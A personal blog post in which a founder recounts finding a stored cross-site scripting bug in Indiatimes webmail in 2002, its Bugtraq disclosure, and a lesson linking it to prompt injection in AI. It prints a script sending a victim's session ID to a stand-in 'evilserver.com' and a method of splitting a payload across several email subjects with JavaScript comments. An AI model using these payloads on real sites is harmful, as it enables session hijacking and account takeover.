---
layout: post
title: "How Curiosity About How Computers Work Led Me to Discover an XSS Bug"
category: "Founder Journey"
tags: [curiosity, security, xss, iit-roorkee, learning-by-inventing]
excerpt: >
  In 2002, as a student at IIT Roorkee, I found a way to take over someone's inbox
  without them ever opening my email. I only had 30 characters to do it. I wasn't
  trying to become a hacker. I just wanted to know how the thing worked.
---

In April 2002, I found a way to take over someone's email session without them ever opening my email.

I was a student at IIT Roorkee, studying Chemical Engineering. Web security was not part of my course.

It started with an annoyance. Someone was bugging me from an indiatimes.com email address.

I could have ignored them. Instead, I got curious about the website they were writing from, and I started poking around.

I ended up finding multiple security bugs in it. This is the story of one of them.

## How does it know it's me?

Indiatimes Email was a very popular web email service at the time.

When you use a website like that, you log in once. Then you click from page to page, and it keeps showing you *your* emails.

But how does it know it's still you?

Most websites used cookies for this. This one didn't.

So where was it keeping my identity?

The answer was sitting in the page itself. It had a hidden form field called `SID`, with a random number in it. That number was the only thing the site needed to recognize you.

Which means that anyone who had your number could be you.

## What if an email could run code?

The second question was about the emails.

The site allowed HTML inside an email. It also allowed JavaScript.

Think about what that means. An email is something a stranger writes. But when you open it, it becomes part of a page your browser trusts. The browser cannot tell which code came from the website and which came from the stranger.

So a stranger's code could read your `SID` and send it somewhere else:

```html
<script>
self.location.href="http://evilserver.com/evil.cgi?SID="+Rform.SID.value
</script>
```

This kind of bug is called cross-site scripting, or XSS. It was already known by then. I didn't invent it.

But there was an obvious objection. What if you simply don't open the stranger's email?

## You don't have to open it

When you click on your inbox, you see a list: who sent each email, and its subject.

The subject is also written by the stranger.

I found that a script in the subject ran as soon as the inbox was opened. You didn't have to read the email. You only had to receive it.

But now there was a new problem.

## The 30-character puzzle

The inbox displayed only the first 30 characters of a subject.

`<SCRIPT></SCRIPT>` alone takes 17 characters.

That leaves 13.

What can you do with 13 characters? Almost nothing.

Before you read on, try to solve it. You can send as many emails as you like, but each subject can have only 30 characters. How would you run a longer piece of code?

.

.

.

Here is what I realized. The limit was on each subject. But the inbox shows many subjects, one below the other, on the same page.

So the code didn't have to fit in one email. It could be broken into pieces.

There was one difficulty. Between two subjects, the page has its own HTML, and that would break the code. I needed the browser to ignore everything in between.

Programming languages already have a way to say "ignore this." **Comments.**

In JavaScript, everything between `/*` and `*/` is ignored. So each piece could end by opening a comment, and the next piece could begin by closing it:

```
<script>/*
*/history.go(-1)/*
*/</script>
```

Three emails. Three harmless-looking fragments. All the HTML between them disappears into the comments.

And one last detail: the newest email appears at the top. So you have to send the pieces in reverse order.

When the three came together, the code sent the browser back to the previous page. Every time you tried to open your inbox, you would be thrown out of it.

There was no advanced mathematics here. No secret knowledge. Just comments, which every beginner learns in the first week, used for something they were not designed for.

## Telling the world

I informed the company. There was no response.

On April 26, 2002, I [published what I had found](https://seclists.org/bugtraq/2002/Apr/391) on Bugtraq, a mailing list where people reported security problems. I wrote it as a dialogue, with a skeptic asking questions and me answering them.

By 2006, Wikipedia's article on cross-site scripting [mentioned it](https://en.wikipedia.org/w/index.php?oldid=72809248) as one of its real-world examples.

## What curiosity really does

When I look back, I don't see a hacking story. The person bugging me was only the spark. What kept me going was a chain of small questions.

How does the site know it's me?

Where does it keep that number?

Who else can write on this page?

What if they don't open the email?

What if I only have 30 characters?

None of these questions is difficult. Each one simply led to the next.

This is what I now try to create as a teacher. In [Learning by Inventing](/learning-by-inventing), we don't hand over the answer. We offer a sequence of small problems, and the learner discovers the idea.

That bug was my own Learning by Inventing exercise. I just didn't have a name for it yet.

## The same bug, again

The mistake behind that bug was simple: **the system could not tell the difference between data and instructions.** An email subject was supposed to be text. The browser treated it as a command.

Today we are connecting AI to our emails, documents and databases. And AI has the same weakness. A sentence hidden inside a document can be mistaken for an instruction.

More than twenty years have passed. The technology is completely different. The question is the same one.

*Who wrote this, and why are we obeying it?*

I think about that question a lot while building [Terno AI](/terno-ai).

So the next time you use something and wonder, "How does it actually do that?", don't let the question go.

**Follow it. You have no idea where it ends.**
